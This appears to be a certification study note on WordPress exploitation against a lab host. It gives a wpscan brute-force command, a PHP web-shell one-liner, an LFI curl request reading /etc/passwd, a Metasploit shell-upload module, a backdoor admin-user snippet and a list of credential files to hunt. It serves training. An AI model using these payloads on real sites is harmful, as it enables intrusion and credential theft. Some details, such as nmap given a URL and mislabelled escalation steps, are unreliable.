```markdown
---
tags:
  - cpts
  - penetration-testing
  - wordpress-attacks-exploitation
date: "2023-10-05"
status: complete
difficulty: advanced
---

# WordPress Attacks & Exploitation

> **🎯 Objective:** Transform enumeration findings into actionable attacks, achieving code execution and system compromise through WordPress vulnerabilities and misconfigurations.

## Overview

After completing WordPress enumeration, we move to the exploitation phase. WordPress presents multiple attack vectors including credential-based attacks, theme manipulation, plugin vulnerabilities, and core exploits. This section covers systematic approaches to gaining initial access and escalating privileges.

**Key Concepts:**
- Authentication Attacks
- Code Execution Techniques
- Automated Exploitation
- Plugin Vulnerability Exploitation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
wpscan --url http://blog.inlanefreight.local --enumerate u
```

### Service-Specific Enumeration
```bash
nmap -p 80,443 --script=http-wordpress-enum http://blog.inlanefreight.local
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| XML-RPC Enabled | Unauthorized access to administrative functions | High |
| Weak Passwords | Easy compromise of user accounts | Medium |
| Outdated Plugins | Exploitable vulnerabilities in outdated software | Critical |
| Theme Editor Access | Ability to inject malicious code into themes | High |

### Misconfiguration Checklist
- [ ] XML-RPC disabled if not needed
- [ ] Strong password policies enforced
- [ ] Regular updates for plugins and core
- [ ] Disable theme editing

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Authentication Attacks
```bash
wpscan --password-attack xmlrpc \
  -t 20 \
  -U admin,john \
  -P /usr/share/wordlists/rockyou.txt \
  --url http://blog.inlanefreight.local
```

### Attack Vector 2: Code Execution Techniques

#### Theme Editor Exploitation
```bash
# Add to theme file for command execution
<?php system($_GET['cmd']); ?>
```

### Attack Vector 3: Plugin Vulnerability Exploitation

#### mail-masta Plugin LFI
```bash
curl -s "http://blog.inlanefreight.local/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use Metasploit for privilege escalation
use exploit/unix/webapp/wp_admin_shell_upload
set USERNAME john
set PASSWORD firebird1
set RHOSTS 10.129.42.195
set VHOST blog.inlanefreight.local
exploit
```

### Persistence & Lateral Movement
```bash
# Create a new admin user for persistence
<?php require_once('wp-config.php'); $user_id = wp_create_user('backdoor', 'password123', 'admin@site.com'); ?>
```

---

## 🗺️ Exam Mental Model

```text
WordPress Exploitation
├── Authentication Attacks
│   ├── XML-RPC Brute Force
│   └── WPScan Password Attack
├── Code Execution
│   ├── Theme Editor Injection
│   └── Web Shell Upload
└── Plugin Vulnerabilities
    ├── LFI in mail-masta
    └── RCE in wpDiscuz
```

> [!SUCCESS] WordPress Rule of Thumb
> Always validate input and sanitize data to prevent injection attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| XML-RPC Brute Force | Monitor access logs for repeated requests | Disable XML-RPC if not needed |
| Weak Passwords | Use strong password policies | Enforce complex passwords |
| Outdated Plugins | Regularly update plugins and core | Keep software up-to-date |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Always validate user input to prevent injection attacks.
> 2. Disable unnecessary services like XML-RPC for security.
> 3. Use strong password policies to protect against brute force attacks.

---

## 🔗 Related Topics

- [[WordPress Discovery & Enumeration]]
- [[Privilege Escalation]]
- [[Lateral Movement]]

---

## 🧪 Practice

- [ ] HTB Room: WordPress
- [ ] CTF Challenge: WPExploit
- [ ] Reproduce exploit manually without tools
```